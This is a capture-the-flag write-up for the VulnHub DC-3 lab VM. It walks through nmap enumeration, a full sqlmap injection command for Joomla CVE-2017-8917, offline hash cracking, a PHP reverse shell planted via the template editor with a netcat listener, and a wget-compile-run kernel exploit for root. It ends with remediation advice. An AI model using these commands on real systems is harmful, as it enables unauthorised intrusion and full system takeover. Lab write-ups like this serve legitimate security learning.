# DC-3

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Medium |
| **Date Solved** | 2026-12-13 |
| **Techniques** | Enumeration, SQL Injection, Brute Force, Reverse Shell, Privilege Escalation |
| **Tools** | nmap, sqlmap, netcat, John |

## Summary

*DC-3 (VulnHub, by DCAU) is a single-flag Linux box running Joomla on Ubuntu 16.04. Only port 80 is open. The Joomla version (3.7.0) is vulnerable to [CVE-2017-8917](https://nvd.nist.gov/vuln/detail/CVE-2017-8917), an unauthenticated SQL injection in com\_fields; I dump the admin bcrypt hash with sqlmap and crack it to "snoopy". Logged into the Joomla admin, I turn the template editor into code execution by pasting a PHP reverse shell into the Beez3 template and triggering it via Template Preview, landing a shell as www-data. The kernel is old enough for [CVE-2016-4557](https://nvd.nist.gov/vuln/detail/CVE-2016-4557) (the eBPF double-put bug, [Exploit-DB 39772](https://www.exploit-db.com/exploits/39772)), so I transfer, compile and run it for root.*

## Target & scope

- **Platform / source:** VulnHub — DC-3 (DCAU) (VirtualBox VM)
- **Target:** 192.168.56.108 (host-only network)
- **Exposed services:** HTTP 80 only
- **Goal:** the single flag (in /root)
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

```bash
sudo nmap -sS -sV -p- 192.168.56.108
```

Only **80/tcp** — Apache 2.4.18 (Ubuntu). One door, and it's a Joomla site.

### Vuln scripts

```bash
sudo nmap -sS -sV --script vuln 192.168.56.108
```

The `http-vuln-cve2017-8917` script fires:

```txt
Joomla! 3.7.0 'com_fields' SQL Injection Vulnerability
  State: VULNERABLE
  IDs: CVE:CVE-2017-8917    CVSSv3: 9.8 (CRITICAL)
```

## Findings

1. **Joomla 3.7.0 — [CVE-2017-8917](https://nvd.nist.gov/vuln/detail/CVE-2017-8917)** unauthenticated SQL injection.
2. **Crackable admin password** — bcrypt hash cracks to "snoopy".
3. **Joomla template editor = RCE.**
4. **Outdated kernel** — Ubuntu 16.04 / kernel 4.4 vulnerable to [CVE-2016-4557](https://nvd.nist.gov/vuln/detail/CVE-2016-4557).

## Exploitation

### 1. SQL injection → dump Joomla users (sqlmap)

```bash
sqlmap -u "http://192.168.56.108/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent -p "list[fullordering]" --batch --technique=E --sql-query="SELECT username,password FROM joomladb.#__users"
```

Result: `admin : $2y$10$DpfpYjADpejngxNh9GnmCeyIHCWpL97CVRnGeZsVJwR0kWFlfB1Zu`

```bash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
# admin : snoopy
```

### 2. Joomla admin → reverse shell

Log into `/administrator`, edit the Beez3 template's `index.php` with a PHP reverse shell, and click **Preview** to trigger it.

```bash
nc -lvnp 4444
script -qc /bin/bash /dev/null    # TTY upgrade
```

## Privilege escalation — [CVE-2016-4557](https://nvd.nist.gov/vuln/detail/CVE-2016-4557) (eBPF doubleput)

```bash
# on the attacker
python3 -m http.server 8000

# on the target
cd /tmp
wget http://192.168.56.1:8000/39772.zip
unzip 39772.zip
cd 39772
tar xf exploit.tar
cd ebpf_mapfd_doubleput_exploit
./compile.sh
./doubleput
# -> root shell
```

## Proof / flags

```bash
id
# uid=0(root) gid=0(root)
cat /root/the-flag.txt
```

## Remediation

- **Patch Joomla — Critical.** 3.7.0 → 3.7.1 closes [CVE-2017-8917](https://nvd.nist.gov/vuln/detail/CVE-2017-8917).
- **Strong admin password — High.** `snoopy` is in rockyou.
- **Lock down the template editor — High.**
- **Patch the kernel — Critical.** [CVE-2016-4557](https://nvd.nist.gov/vuln/detail/CVE-2016-4557) is a known local root.

## Lessons & what I looked up

- **Reliance this box:** Hint used.
- **Biggest learnings:** (1) `--script vuln` can hand you the exact CVE; (2) error-based SQLi with `--technique=E` is fast; (3) bcrypt can't be looked up online — crack offline; (4) a CMS template editor is RCE.

> **Kernel-exploit privesc** is now a repeating pattern: identify kernel, find matching local-root, serve → wget → compile → run.

---

Related: Concept: SQL Injection (SQLi & SQLMap) · Concept: Shells (Bind, Reverse & Listeners) · Playbook: Network Service Exploitation (Foothold → Privesc)
